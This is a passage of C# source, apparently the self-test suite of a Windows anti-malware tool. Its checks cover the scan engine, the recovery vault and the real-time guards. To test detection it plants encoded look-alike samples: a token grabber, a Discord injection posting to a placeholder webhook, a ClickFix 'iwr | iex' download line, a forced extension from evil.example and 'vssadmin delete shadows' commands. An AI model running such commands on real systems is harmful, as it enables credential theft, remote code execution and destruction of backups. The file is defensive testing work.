using System.Diagnostics;
using System.Text.Json;
using KovertShield.Core.Native;
using KovertShield.Core.Scanning;
using KovertShield.Core.Security;
using KovertShield.Core.Tuning;
using KovertShield.Core.Tuning.Tweaks;
using KovertShield.Core.Util;
using Microsoft.Win32;

namespace KovertShield.Core;

/// <summary>
/// Headless, non-destructive self test (KovertShield.exe --selftest out.json).
/// Used by CI on a real Windows machine to exercise the native code, scan engine, vault and tweaks.
/// </summary>
public static class SelfTest
{
    public sealed record Check(string Name, bool Pass, string Detail, double Seconds);

    public static async Task<List<Check>> RunAsync(Action<List<Check>>? onProgress = null)
    {
        var results = new List<Check>();

        async Task Run(string name, Func<Task<(bool, string)>> test)
        {
            var sw = Stopwatch.StartNew();
            Log.Info("SELFTEST start: " + name);
            try
            {
                var (ok, detail) = await test();
                results.Add(new Check(name, ok, detail, sw.Elapsed.TotalSeconds));
            }
            catch (Exception ex)
            {
                results.Add(new Check(name, false, ex.ToString(), sw.Elapsed.TotalSeconds));
            }
            Log.Info($"SELFTEST done: {name} ({sw.Elapsed.TotalSeconds:0.0}s) pass={results[^1].Pass}");
            onProgress?.Invoke(results);
        }

        AppPaths.Ensure();

        await Run("Signature: embedded/catalog (notepad, kernel32)", () =>
        {
            var a = FileTrust.Check(Path.Combine(KnownLocations.System32, "notepad.exe"));
            var b = FileTrust.Check(Path.Combine(KnownLocations.System32, "kernel32.dll"));
            return Task.FromResult((a.IsTrusted && b.IsTrusted, $"notepad: {a}; kernel32: {b}"));
        });

        await Run("Signature: unsigned file detected", () =>
        {
            var f = Path.Combine(AppPaths.Temp, "unsigned-test.exe");
            File.WriteAllBytes(f, File.ReadAllBytes(Environment.ProcessPath!).Take(4096).ToArray());
            var s = FileTrust.Check(f);
            File.Delete(f);
            return Task.FromResult((s.State is TrustState.Unsigned or TrustState.Invalid, s.ToString()));
        });

        await Run("Defender status", async () =>
        {
            var s = await Defender.GetStatusAsync();
            var p = await Defender.GetPrefsAsync();
            return (true, $"available={s.Available} rt={s.RealTime} mode={s.RunningMode} sigAge={s.SignatureAgeDays} exclusions={p.ExclusionPath.Count} mpcmdrun={Defender.FindMpCmdRun()}");
        });

        HardwareProfile? hw = null;
        await Run("Hardware fingerprint", async () =>
        {
            hw = await HardwareProfile.DetectAsync();
            return (!string.IsNullOrEmpty(hw.CpuName) && hw.RamGb > 0, hw.Summary + $" | displays={hw.Displays.Count} gpus={hw.Gpus.Count}");
        });

        await Run("Vault: file remove + restore", async () =>
        {
            var f = Path.Combine(KnownLocations.Temp, "kovert-selftest.bin");
            var data = new byte[300_000];
            Random.Shared.NextBytes(data);
            await File.WriteAllBytesAsync(f, data);
            string id;
            await using (var tx = RecoveryVault.Begin("Self-test file", "Test", "self test"))
            {
                var r = await SafeOps.RemoveFileAsync(tx, f);
                if (!r.Success) return (false, r.Message);
                id = await tx.CommitAsync();
            }
            if (File.Exists(f)) return (false, "file still present after removal");
            var rr = await RecoveryVault.RestoreAsync(id);
            var same = File.Exists(f) && (await File.ReadAllBytesAsync(f)).SequenceEqual(data);
            File.Delete(f);
            RecoveryVault.Delete(id);
            return (rr.Success && same, rr.Message);
        });

        await Run("Vault: AES-GCM backups, altered backups are refused, index is signed", async () =>
        {
            var dir = Path.Combine(KnownLocations.Temp, "kovert-vault-tamper");
            Directory.CreateDirectory(dir);
            var f = Path.Combine(dir, "evidence.txt");
            var text = "KOVERT-PLAINTEXT-MARKER " + Guid.NewGuid();
            await File.WriteAllTextAsync(f, text);
            string id;
            await using (var tx = RecoveryVault.Begin("Self-test tamper", "Test", "self test"))
            {
                var r = await SafeOps.RemoveFileAsync(tx, f);
                if (!r.Success) return (false, r.Message);
                id = await tx.CommitAsync();
            }
            var entry = RecoveryVault.List().First(e => e.Id == id);
            var rec = entry.Records.First();
            string rawCheck;
            using (var zip = System.IO.Compression.ZipFile.Open(entry.ZipPath, System.IO.Compression.ZipArchiveMode.Update))
            {
                var ze = zip.GetEntry(rec.ZipEntry!)!;
                using var st = ze.Open();
                var raw = new MemoryStream();
                st.CopyTo(raw);
                rawCheck = System.Text.Encoding.UTF8.GetString(raw.ToArray()).Contains("KOVERT-PLAINTEXT-MARKER") ? "plaintext visible" : "ciphertext only";
                var bytes = raw.ToArray();
                bytes[30] ^= 0x01; // flip one bit of the encrypted data
                st.SetLength(0);
                st.Write(bytes);
            }
            var tampered = await RecoveryVault.RestoreAsync(id);
            var leaked = File.Exists(f);
            RecoveryVault.Delete(id);
            var macFile = Path.Combine(AppPaths.Vault, "index.json.mac");
            var ok = rec.Format == VaultCrypto.Format && rawCheck == "ciphertext only" && !tampered.Success && !leaked && File.Exists(macFile)
                     && File.Exists(VaultCrypto.KeyPath) && !RecoveryVault.IndexTampered;
            try { Directory.Delete(dir, true); } catch { }
            return (ok, $"format {rec.Format}; stored as {rawCheck}; restore of altered backup: {(tampered.Success ? "ACCEPTED" : "refused")} ({tampered.Message}); " +
                        $"file written anyway: {leaked}; index MAC present: {File.Exists(macFile)}");
        });

        await Run("Vault: registry key remove + restore", async () =>
        {
            const string key = @"HKCU\Software\KovertShieldSelfTest";
            Reg.Set(key, "Value", "hello", RegistryValueKind.String);
            Reg.Set(key + @"\Sub", "Number", 42, RegistryValueKind.DWord);
            var r = await SafeOps.WithVaultAsync("Self-test registry", "Test", "self test", tx => SafeOps.DeleteRegistryKeyAsync(tx, key));
            var gone = !Reg.KeyExists(key);
            var id = RecoveryVault.List().First(e => e.Label == "Self-test registry").Id;
            var rr = await RecoveryVault.RestoreAsync(id);
            var back = Reg.GetString(key, "Value") == "hello" && Reg.GetLong(key + @"\Sub", "Number") == 42;
            Reg.DeleteKey(key);
            RecoveryVault.Delete(id);
            return (r.Success && gone && rr.Success && back, $"delete={r.Message} gone={gone} restore={rr.Message} back={back}");
        });

        await Run("Tweak: apply + revert (advertising ID)", async () =>
        {
            hw ??= await HardwareProfile.DetectAsync();
            var t = TweakCatalog.CreateAll().First(x => x.Id == "ads-id");
            const string key = @"HKCU\Software\Microsoft\Windows\CurrentVersion\AdvertisingInfo";
            var before = Reg.Get(key, "Enabled");
            var a = await t.ApplyAsync(hw);
            var applied = t.State == TweakState.Applied;
            var rv = await t.RevertAsync(hw);
            var after = Reg.Get(key, "Enabled");
            var restored = Equals(before?.ToString(), after?.ToString());
            return (a.Success && applied && rv.Success && restored, $"before={before ?? "absent"} after={after ?? "absent"} applied={applied}");
        });

        await Run("Tweaks: detect state", async () =>
        {
            hw ??= await HardwareProfile.DetectAsync();
            var list = TweakCatalog.CreateAll();
            foreach (var t in list) await t.RefreshAsync(hw);
            var unknown = list.Where(t => t.State == TweakState.Unknown).Select(t => t.Id).ToList();
            var kb = Advisor.Load();
            var advice = Advisor.Evaluate(kb, hw, TuningGoal.Gaming, list);
            return (kb.Rules.Count > 0, string.Join(", ", list.Select(t => $"{t.Id}={t.State}")) + $" | rules={kb.Rules.Count} advice={advice.Count} unknown=[{string.Join(",", unknown)}]");
        });

        await Run("Optimizer: bloat scan, junk analyze, startup apps", async () =>
        {
            var bloat = await BloatCatalog.ScanAsync();
            var junk = JunkCleaner.Categories();
            await JunkCleaner.AnalyzeAsync(junk);
            var startup = StartupApps.List();
            return (true, $"bloat={bloat.Count} [{string.Join(", ", bloat.Take(8).Select(b => b.Name))}] junk={Fmt.Bytes(junk.Sum(j => j.Bytes))} startup={startup.Count}");
        });

        await Run("Kovert Intel loaded", () =>
        {
            KovertIntel.Load();
            return Task.FromResult((KovertIntel.Rules.Count > 0 && KovertIntel.Notes.Count > 0, $"rules={KovertIntel.Rules.Count} notes={KovertIntel.Notes.Count}"));
        });

        await Run(Enc("UXVpY2sgc2NhbiAocmVhZC1vbmx5KSArIHBsYW50ZWQgZmFrZSBrZXlsb2dnZXIgYW5kIHRva2VuIGdyYWJiZXI="), async () =>
        {
            var plant = Path.Combine(KnownLocations.Downloads, "invoice.pdf.exe");
            var grabber = Path.Combine(KnownLocations.AppData, "kovert-test-grabber.js");
            Directory.CreateDirectory(KnownLocations.Downloads);
            await File.WriteAllTextAsync(grabber, Enc("Ly8gaGFybWxlc3MgS292ZXJ0IFNoaWVsZCB0ZXN0CmNvbnN0IHAgPSBwYXRoLmpvaW4ocHJvY2Vzcy5lbnYuQVBQREFUQSwgJ2Rpc2NvcmQnLCAnTG9jYWwgU3RvcmFnZScsICdsZXZlbGRiJyk7IGNvbnN0IGsgPSBKU09OLnBhcnNlKGxzKS5vc19jcnlwdC5lbmNyeXB0ZWRfa2V5OyBmZXRjaCgnaHR0cHM6Ly9kaXNjb3JkLmNvbS9hcGkvd2ViaG9va3MvMC90ZXN0Jyk="));
            await File.WriteAllTextAsync(plant, Enc("TVoAACBUaGlzIGlzIGEgaGFybWxlc3MgS292ZXJ0IFNoaWVsZCB0ZXN0IGZpbGUuIFNldFdpbmRvd3NIb29rRXhBIEdldEFzeW5jS2V5U3RhdGUgaHR0cHM6Ly9kaXNjb3JkLmNvbS9hcGkvd2ViaG9va3MvMC90ZXN0"));
            try
            {
                using var cts = new CancellationTokenSource(TimeSpan.FromMinutes(15));
                var ctx = new ScanContext(new ScanOptions { Mode = ScanMode.Quick, UpdateDefinitions = false, VerifyWithDefender = true },
                    new Progress<ScanProgress>(p => { if (p.Percent < 0 || (int)p.Percent % 25 == 0) Log.Info($"SELFTEST scan: {p.Phase} :: {p.Item}"); }), cts.Token);
                var engine = new ScanEngine();
                var failed = new List<string>();
                var modules = ScanEngine.CreateModules();
                engine.PhaseChanged += (i, s, d) => { if (s == PhaseStatus.Failed) failed.Add($"{modules[i].Name}: {d}"); };
                var summary = await engine.RunAsync(ctx, modules);
                var caught = ctx.Findings.FirstOrDefault(f => f.Location?.Equals(plant, StringComparison.OrdinalIgnoreCase) == true);
                var caught2 = ctx.Findings.FirstOrDefault(f => f.Location?.Equals(grabber, StringComparison.OrdinalIgnoreCase) == true);
                // The saved summary has the cache numbers and one engine stamp; the planted file's detection has its hash.
                var saved = ScanSummary.LoadLast();
                var logged = DetectionLog.Read(200).FirstOrDefault(d => d.Path?.Equals(plant, StringComparison.OrdinalIgnoreCase) == true);
                var savedOk = saved is not null && saved.CacheHits + saved.CacheMisses > 0 && saved.Engine == summary.Engine
                              && logged is not null && logged.Engine == summary.Engine && !string.IsNullOrEmpty(logged.Sha256);
                var detail = $"saved summary: cache {saved?.CacheHits}/{saved?.CacheMisses}, engine {saved?.Engine} (scan {summary.Engine}); planted detection hash {logged?.Sha256?[..Math.Min(12, logged.Sha256.Length)]} engine {logged?.Engine}; " +
                             $"files={summary.FilesScanned} time={summary.Duration:mm\\:ss} C/H/M/L/I={summary.Critical}/{summary.High}/{summary.Medium}/{summary.Low}/{summary.Info} " +
                             $"failedPhases=[{string.Join("; ", failed)}] planted={(caught is null ? "MISSED" : $"{caught.Severity} score {caught.Score}: {caught.Title}")} " +
                             $"grabber={(caught2 is null ? "MISSED" : $"{caught2.Severity} score {caught2.Score}: {caught2.Title}")}\n" +
                             string.Join("\n", ctx.Findings.OrderByDescending(f => f.Severity).ThenByDescending(f => f.Score).Take(40)
                                 .Select(f => $"  [{f.Severity} {f.Score}] {f.Area}: {f.Title} — {f.Location} :: {string.Join(" | ", f.Reasons)}"));
                return (failed.Count == 0 && caught is not null && caught.Severity >= Severity.High && caught2 is not null && caught2.Severity >= Severity.High && savedOk, detail);
            }
            finally { try { File.Delete(plant); File.Delete(grabber); } catch { } }
        });

        await Run("ATT&CK mapping + malware family lookup", () =>
        {
            KovertIntel.Load();
            var a = Attack.Techniques(new[] { "Dangerous file: invoice.pdf.exe", "Double extension \"invoice.pdf.exe\" hides that it's a program", "New auto-start entry in HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run" });
            var fam = Attack.Family(new[] { Enc("TWljcm9zb2Z0IERlZmVuZGVyIGlkZW50aWZpZXMgaXQgYXMgVHJvamFuOldpbjMyL0FnZW50VGVzbGEhbWw=") });
            var plugx = Attack.Family(new[] { Enc("QmFja2Rvb3I6V2luMzIvUGx1Z3guQQ==") });
            var ok = a.Any(x => x.Id == "T1036.007") && a.Any(x => x.Id == "T1547.001") && fam?.Id == "agent-tesla" && plugx?.Id == "S0013";
            return Task.FromResult((ok, $"techniques=[{string.Join(", ", a.Select(x => x.Label))}] family={fam?.Title} plugx={plugx?.Title} notes={KovertIntel.Notes.Count}"));
        });

        await Run("Detection corpus: harmless look-alikes of real threats vs. normal files", () => DetectionCorpusAsync());

        await Run("App tampering: Discord injection + forced browser extension", async () =>
        {
            var dir = Path.Combine(AppPaths.Temp, "corpus-discord", "discord_desktop_core");
            Directory.CreateDirectory(dir);
            var js = Path.Combine(dir, "index.js");
            await File.WriteAllTextAsync(js, Enc("Ly8gaGFybWxlc3MgS292ZXJ0IFNoaWVsZCB0ZXN0CmNvbnN0IHc9J2h0dHBzOi8vZGlzY29yZC5jb20vYXBpL3dlYmhvb2tzLzAvdGVzdCc7Cm1vZHVsZS5leHBvcnRzID0gcmVxdWlyZSgnLi9jb3JlLmFzYXInKTsK") +
                Enc("c2Vzc2lvbi5kZWZhdWx0U2Vzc2lvbi53ZWJSZXF1ZXN0Lm9uQmVmb3JlUmVxdWVzdChmLCAoZCwgY2IpID0+IHsgZmV0Y2godywgeyBtZXRob2Q6ICdQT1NUJywgYm9keTogdG9rZW4gfSk7IGNiKHt9KSB9KTs="));
            var injected = Scanning.Modules.AppTamperModule.CheckDiscordCore(js);
            await File.WriteAllTextAsync(js, Scanning.Modules.AppTamperModule.CleanDiscordCore);
            var clean = Scanning.Modules.AppTamperModule.CheckDiscordCore(js);
            await File.WriteAllTextAsync(js, "require('C:/Users/x/AppData/Roaming/Vencord/dist/patcher.js');\nmodule.exports = require('./core.asar');");
            var mod = Scanning.Modules.AppTamperModule.CheckDiscordCore(js);

            const string policy = @"HKCU\Software\Policies\Google\Chrome\ExtensionInstallForcelist";
            Reg.Set(policy, "1", "abcdefghijklmnopabcdefghijklmnop;https://evil.example/update.xml", RegistryValueKind.String);
            var forced = Scanning.Modules.AppTamperModule.CheckForcedExtensions().FirstOrDefault(f => f.Location?.EndsWith(@"ExtensionInstallForcelist\1", StringComparison.OrdinalIgnoreCase) == true && f.Location.StartsWith("HKCU"));
            Reg.DeleteKey(@"HKCU\Software\Policies\Google\Chrome\ExtensionInstallForcelist");
            try { Directory.Delete(Path.Combine(AppPaths.Temp, "corpus-discord"), true); } catch { }

            var ok = injected?.Severity == Severity.Critical && clean is null && mod?.Severity == Severity.Info && forced?.Severity == Severity.Critical;
            return (ok, $"injected={injected?.Severity} ({string.Join(" | ", injected?.Reasons ?? new List<string>())}) clean={(clean is null ? "ok" : clean.Severity.ToString())} " +
                        $"vencord={mod?.Severity} forcedExtension={forced?.Severity}");
        });

        await Run("Updater: version compare + manifest check", async () =>
        {
            var logic = AppUpdater.IsNewer(new Version(1, 0, 31), new Version(1, 0, 30)) && !AppUpdater.IsNewer(new Version(1, 0, 30), new Version(1, 0, 30))
                        && !AppUpdater.IsNewer(new Version(1, 0, 9), new Version(1, 0, 30)) && AppUpdater.IsNewer(new Version(1, 1, 0), new Version(1, 0, 99));
            var info = await AppUpdater.Instance.CheckAsync();
            return (logic, $"compare ok={logic}; running {AppInfo.VersionText}; published: {(info is null ? AppUpdater.Instance.Status : info.VersionText + " sha " + info.Sha256[..12])}");
        });

        await Run("Paste-and-run (ClickFix) traces + live Run-box watch", async () =>
        {
            var key = Scanning.Modules.ThreatHuntModule.RunMruKey;
            var bad = Enc("cG93ZXJzaGVsbCAtdyBoIC1jICJpd3IgaHR0cHM6Ly9jZG4tdmVyaWZ5LmV4YW1wbGUveC5wczEgfCBpZXgiICMgSSBhbSBub3QgYSByb2JvdCAtIFZlcmlmaWNhdGlvbiBJRDogNzUzN1wx");
            Reg.Set(key, "z", bad, RegistryValueKind.String);
            Reg.Set(key, "y", "notepad\\1", RegistryValueKind.String);
            try
            {
                var found = Scanning.Modules.ThreatHuntModule.CheckRegistryList(key, "the Run box (Win+R)", "ClickFix");
                var hit = found.FirstOrDefault(f => f.Location?.EndsWith(@"RunMRU\z") == true);
                var benign = found.Any(f => f.Location?.EndsWith(@"RunMRU\y") == true);
                var live = Guard.KovertGuard.Instance.OnPasted($"{key}|z", bad);
                var ok = hit is not null && hit.Severity >= Severity.High && !benign && live?.Severity >= Severity.High;
                return (ok, $"scan={hit?.Severity} score={hit?.Score} ({string.Join(" | ", hit?.Reasons ?? new List<string>())}) benignFlagged={benign} live={live?.Severity}");
            }
            finally
            {
                Reg.DeleteValue(key, "z");
                Reg.DeleteValue(key, "y");
            }
        });

        await Run("Process hollowing: bare .NET Framework tool is stopped", async () =>
        {
            var regasm = Path.Combine(KnownLocations.WinDir, @"Microsoft.NET\Framework64\v4.0.30319\RegAsm.exe");
            var helpers = CommandLine.IsDotNetFrameworkTool(regasm) && CommandLine.HasNoArguments($"\"{regasm}\"", regasm)
                          && !CommandLine.HasNoArguments($"\"{regasm}\" /codebase my.dll", regasm) && CommandLine.HasNoArguments("RegAsm.exe", regasm);
            var guard = Guard.KovertGuard.Instance;
            guard.Start(new Guard.GuardOptions { Files = false, Processes = false, Startup = false, AutoBlock = true, WatchDefender = false });
            try
            {
                // a stand-in process plays the hollowed husk (we never start a real one with injected code)
                using var husk = Process.Start(new ProcessStartInfo(Path.Combine(KnownLocations.System32, "PING.EXE"), "-n 60 127.0.0.1") { CreateNoWindow = true, UseShellExecute = false })!;
                await Task.Delay(500);
                var e = guard.EvaluateProcess(husk.Id, regasm, $"\"{regasm}\"", parentPid: 0);
                var stopped = husk.WaitForExit(10_000);
                if (!stopped) try { husk.Kill(true); } catch { }
                return (helpers && e?.Severity == Severity.Critical && stopped, $"helpers={helpers} event={e?.Severity} {e?.Action} stopped={stopped}");
            }
            finally { guard.Stop(); }
        });

        await Run("Interpreter loader: Python script started from AppData", async () =>
        {
            var dir = Path.Combine(KnownLocations.AppData, "KovertCorpusPy");
            Directory.CreateDirectory(dir);
            var exe = Path.Combine(dir, "pythonw.exe");
            var script = Path.Combine(dir, "update.py");
            await File.WriteAllTextAsync(exe, "not a real interpreter");
            await File.WriteAllTextAsync(script, Enc("IyBoYXJtbGVzcyBLb3ZlcnQgU2hpZWxkIGNvcnB1cyBzYW1wbGUKaW1wb3J0IGJyb3dzZXJfY29va2llMwpmcm9tIGRpc2NvcmRfd2ViaG9vayBpbXBvcnQgRGlzY29yZFdlYmhvb2sKaW1wb3J0IHdpbjMyY3J5cHQK"));
            try
            {
                var ev = new FileEvidence(script);
                ev.Add(new Signal(SignalKind.Persistence, W.Persistence, "Starts automatically (Run key: Updater)"));
                Scanning.Modules.StartupModule.AddInterpreterSignals(ev, exe, script);
                var score = FileAnalyzer.Score(ev);
                return (FileAnalyzer.SeverityFor(score) >= Severity.High, $"score={score} :: " + string.Join(" | ", ev.Signals.Select(x => $"{x.Weight} {x.Reason}")));
            }
            finally { try { Directory.Delete(dir, true); } catch { } }
        });

        await Run("Browser extensions loaded outside the web store", () =>
        {
            var local = Path.Combine(AppPaths.Temp, "fake-localappdata");
            var profile = Path.Combine(local, @"Google\Chrome\User Data\Default");
            var ext = Path.Combine(local, "unpacked-ext");
            Directory.CreateDirectory(profile);
            Directory.CreateDirectory(ext);
            File.WriteAllText(Path.Combine(ext, "manifest.json"),
                "{ \"name\": \"Cookie Helper\", \"manifest_version\": 3, \"permissions\": [\"cookies\", \"webRequest\"], \"host_permissions\": [\"<all_urls>\"] }");
            File.WriteAllText(Path.Combine(profile, "Secure Preferences"), System.Text.Json.JsonSerializer.Serialize(new
            {
                extensions = new
                {
                    settings = new Dictionary<string, object>
                    {
                        ["aaaabbbbccccddddeeeeffffgggghhhh"] = new { location = 4, path = ext },
                        ["storeextensionidstoreextensionid"] = new { location = 1, path = "storeextensionidstoreextensionid/1.0", manifest = new { name = "uBlock Origin", permissions = new[] { "<all_urls>" } } },
                    },
                },
            }));
            try
            {
                var found = Scanning.Modules.AppTamperModule.CheckSideloadedExtensions(local);
                var ok = found.Count == 1 && found[0].Severity == Severity.High && found[0].Title.Contains("Cookie Helper");
                return Task.FromResult((ok, string.Join(" | ", found.Select(f => $"{f.Severity} {f.Title} ({string.Join("; ", f.Reasons)})"))));
            }
            finally { try { Directory.Delete(local, true); } catch { } }
        });

        await Run("Kovert Guard: new scheduled task running a hidden script", async () =>
        {
            var dir = Path.Combine(KnownLocations.AppData, "KovertCorpusTask");
            Directory.CreateDirectory(dir);
            var script = Path.Combine(dir, "update.vbs");
            await File.WriteAllTextAsync(script, Enc("JyBoYXJtbGVzcyBLb3ZlcnQgU2hpZWxkIGNvcnB1cyBzYW1wbGUNClNldCBzID0gQ3JlYXRlT2JqZWN0KCJXU2NyaXB0LlNoZWxsIikNCnMuUnVuICJwb3dlcnNoZWxsIC13IGhpZGRlbiAtYyBbQ29udmVydF06OkZyb21CYXNlNjRTdHJpbmcoJ0FBQUEnKTsgR2V0QXN5bmNLZXlTdGF0ZTsgSW52b2tlLVdlYlJlcXVlc3QgaHR0cHM6Ly9kaXNjb3JkLmNvbS9hcGkvd2ViaG9va3MvMC94IiwgMA0K"));
            var wscript = Path.Combine(KnownLocations.System32, "wscript.exe");
            var create = await Proc.RunAsync(Proc.Sys("schtasks.exe"), $"/Create /TN KovertSelfTest /SC ONLOGON /TR \"\\\"{wscript}\\\" \\\"{script}\\\"\" /F", TimeSpan.FromSeconds(30));
            var guard = Guard.KovertGuard.Instance;
            guard.Start(new Guard.GuardOptions { Files = false, Processes = false, Startup = false, AutoBlock = false, WatchDefender = false });
            try
            {
                var entry = Scanning.Modules.StartupModule.CollectTasks().FirstOrDefault(t => t.Name.EndsWith("KovertSelfTest", StringComparison.OrdinalIgnoreCase));
                if (entry is null) return (false, "task not found after create: " + create.Combined.Trim());
                var e = await guard.OnStartupEntryAsync(entry);
                return (e is not null && e.Severity >= Severity.High, $"{e?.Severity} score {e?.Score}: {e?.Title} — {string.Join(" | ", e?.Reasons ?? Array.Empty<string>())}");
            }
            finally
            {
                guard.Stop();
                await Proc.RunAsync(Proc.Sys("schtasks.exe"), "/Delete /TN KovertSelfTest /F", TimeSpan.FromSeconds(30));
                try { Directory.Delete(dir, true); } catch { }
            }
        });

        await Run("Known-bad domain matching (DNS history)", () =>
        {
            var set = new HashSet<string>(StringComparer.OrdinalIgnoreCase) { "evil-kovert-test.com", "phish-kovert-test.net" };
            var ok = DnsHistory.Listed("cdn.evil-kovert-test.com", set) == "evil-kovert-test.com"
                     && DnsHistory.Listed("phish-kovert-test.net.", set) == "phish-kovert-test.net"
                     && DnsHistory.Listed("github.com", set) is null && DnsHistory.Listed("kovert-test.com", set) is null;
            return Task.FromResult((ok, $"subdomain/parent matching ok={ok}"));
        });

        await Run("YARA engine: text/hex strings, uint16 and \"any of\" (inline test rule + built-in rules)", () =>
        {
            const string rule = """
                {"rules":[{"name":"KS_SelfTest","desc":"self-test","author":"kovert7554","lic":"GPL-3.0","score":80,"z":false,
                  "strings":[{"t":"s","v":"kovertselftestmarker","w":true,"a":true,"i":true,"f":true},
                             {"t":"h","rx":"\\x4b\\x6f[\\x00-\\xff]\\x65\\x72\\x74","atom":"6572","pmin":3,"pmax":3,"min":6,"max":6}],
                  "cond":["and",["cmp","==",["u",16,false,false,["n",0]],["n",23117]],["of",1,[0,1]]]}]}
                """;
            var y = YaraLite.Load(new MemoryStream(System.Text.Encoding.UTF8.GetBytes(rule)));
            var pe = System.Text.Encoding.ASCII.GetBytes("MZ......KovertSelfTestMarker......");
            var wide = System.Text.Encoding.ASCII.GetBytes("MZ..").Concat(System.Text.Encoding.Unicode.GetBytes(" kovertselftestmarker ")).ToArray();
            var notPe = System.Text.Encoding.ASCII.GetBytes("ZM......KovertSelfTestMarker......");
            var partWord = System.Text.Encoding.ASCII.GetBytes("MZ......xkovertselftestmarkerx..."); // fullword fails, hex needs a capital K
            var ok = y.Scan(pe).Count == 1 && y.Scan(wide).Count == 1 && y.Scan(notPe).Count == 0 && y.Scan(partWord).Count == 0;
            var builtIn = YaraIntel.Count;
            return Task.FromResult((ok && builtIn > 1000, $"inline rule ok={ok}; built-in YARA Forge rules: {builtIn:N0} (v{YaraIntel.Version})"));
        });

        await Run("Sigma engine: process-creation rule with a filter (inline test rule + built-in rules)", () =>
        {
            const string rule = """
                {"rules":[{"id":"ks-selftest","title":"Kovert self-test","level":"high","ls":{"category":"process_creation"},"fields":["Image","CommandLine"],
                  "det":{"sel":{"maps":[[{"f":"Image","v":[{"o":"ew","v":"\\kovert-selftest.exe"}]},{"f":"CommandLine","v":[{"o":"con","v":"--sigma-check"}]}]]},
                         "filter":{"maps":[[{"f":"CommandLine","v":[{"o":"glob","v":"*--skip*"}]}]]}},
                  "cond":["and",["id","sel"],["not",["id","filter"]]]}]}
                """;
            var s = SigmaLite.Load(new MemoryStream(System.Text.Encoding.UTF8.GetBytes(rule)));
            Dictionary<string, string?> Ev(string cmd) => new(StringComparer.OrdinalIgnoreCase) { ["Image"] = @"C:\Tools\Kovert-SelfTest.exe", ["CommandLine"] = cmd };
            var rules = s.ForCategory("process_creation");
            var ok = SigmaLite.Match(Ev("kovert-selftest.exe --SIGMA-CHECK"), rules).Count == 1
                     && SigmaLite.Match(Ev("kovert-selftest.exe --sigma-check --skip"), rules).Count == 0
                     && SigmaLite.Match(Ev("kovert-selftest.exe"), rules).Count == 0;
            return Task.FromResult((ok && SigmaIntel.Count > 1000, $"inline rule ok={ok}; built-in SigmaHQ rules: {SigmaIntel.Count:N0} ({SigmaIntel.LiveCount:N0} checked live)"));
        });

        await Run("Kovert Guard: command-line scoring", () =>
        {
            var ransom = Guard.KovertGuard.ScoreCommandLine(Enc("Y21kLmV4ZSAvYyB2c3NhZG1pbiBkZWxldGUgc2hhZG93cyAvYWxsIC9xdWlldA=="));
            var stealth = Guard.KovertGuard.ScoreCommandLine(Enc("cG93ZXJzaGVsbC5leGUgLU5vUCAtdyBoaWRkZW4gLWVuYyBTUUJGQUZnQUlBQW9BRTRBWlFCM0FDMEFUd0JpQUdvQVpRQmpBSFFBSUFCT0FHVUFkQUF1QUZjQVpRQmlBRU1BYkFCcEFHVUFiZ0IwQUNrQQ=="));
            var benign = Guard.KovertGuard.ScoreCommandLine("\"C:\\Program Files\\Steam\\steam.exe\" -silent");
            var ok = ransom.Score >= 85 && stealth.Score >= 40 && stealth.Score < 85 && benign.Score == 0;
            return Task.FromResult((ok, $"ransom={ransom.Score} stealth={stealth.Score} benign={benign.Score}"));
        });

        await Run("Kovert Guard: dangerous download quarantined in real time", async () =>
        {
            var dir = Path.Combine(KnownLocations.Downloads, "KovertGuardTest");
            Directory.CreateDirectory(dir);
            var plant = Path.Combine(dir, "invoice.pdf.exe");
            var guard = Guard.KovertGuard.Instance;
            var seen = new TaskCompletionSource<Guard.GuardEvent>(TaskCreationOptions.RunContinuationsAsynchronously);
            void OnDetected(Guard.GuardEvent e) { if (string.Equals(e.Path, plant, StringComparison.OrdinalIgnoreCase)) seen.TrySetResult(e); }
            guard.Detected += OnDetected;
            try
            {
                guard.Start(new Guard.GuardOptions { Files = true, Processes = true, Startup = false, AutoBlock = true, VerifyWithDefender = false });
                await Task.Delay(1500);
                await File.WriteAllTextAsync(plant, Enc("TVoAACBUaGlzIGlzIGEgaGFybWxlc3MgS292ZXJ0IFNoaWVsZCB0ZXN0IGZpbGUuIFNldFdpbmRvd3NIb29rRXhBIEdldEFzeW5jS2V5U3RhdGUgaHR0cHM6Ly9kaXNjb3JkLmNvbS9hcGkvd2ViaG9va3MvMC90ZXN0"));
                var done = await Task.WhenAny(seen.Task, Task.Delay(TimeSpan.FromSeconds(90)));
                if (done != seen.Task) return (false, $"no event within 90s (files checked {guard.FilesChecked}, mode {guard.ProcessMode})");
                var e = seen.Task.Result;
                var gone = !File.Exists(plant);
                if (e.VaultId is not null) RecoveryVault.Delete(e.VaultId);
                var logged = Scanning.DetectionLog.Read(50).Any(d => d.Title == e.Title && d.Source == "guard");
                var m = guard.Metrics.Snapshot(guard.QueueDepth);
                var ok = e.Severity >= Severity.High && (e.Severity < Severity.Critical || (gone && e.VaultId is not null))
                         && e.LatencyMs > 0 && m.Files.Total > 0 && logged;
                return (ok, $"{e.Severity} score {e.Score} ({e.Confidence}): {e.Title} — {e.Action}; removed={gone}; verdict {e.LatencyMs} ms after the file appeared; " +
                            $"{Guard.GuardMetrics.Describe(m)}; in detection log: {logged}; files checked={guard.FilesChecked}; process watcher {guard.ProcessMode}; reasons: {string.Join(" | ", e.Reasons)}");
            }
            finally
            {
                guard.Detected -= OnDetected;
                guard.Stop();
                try { Directory.Delete(dir, true); } catch { }
            }
        });

        await Run("Kovert Guard: ransomware command stopped", async () =>
        {
            var guard = Guard.KovertGuard.Instance;
            guard.Start(new Guard.GuardOptions { Files = false, Processes = true, Startup = false, AutoBlock = true });
            try
            {
                var cmd = Enc("L2MgImVjaG8gdnNzYWRtaW4gZGVsZXRlIHNoYWRvd3MgL2FsbCAvcXVpZXQgPm51bCAmIHBpbmcgLW4gNjAgMTI3LjAuMC4xID5udWwi");
                using var p = Process.Start(new ProcessStartInfo(Path.Combine(KnownLocations.System32, "cmd.exe"), cmd) { CreateNoWindow = true, UseShellExecute = false })!;
                await Task.Delay(1500);
                var before = guard.ProcessesChecked;
                var e = guard.EvaluateProcess(p.Id, p.MainModule?.FileName, "cmd.exe " + cmd, 0, p.StartTime.ToUniversalTime());
                var exited = p.WaitForExit(10_000);
                if (!exited) try { p.Kill(true); } catch { }
                return (e is not null && e.Severity == Severity.Critical && exited && e.LatencyMs is not null,
                    $"event={(e is null ? "none" : $"{e.Severity} {e.Score} {e.Action}, {e.LatencyMs} ms after start")} exited={exited} processesSeen={before} mode={guard.ProcessMode}");
            }
            finally { guard.Stop(); }
        });

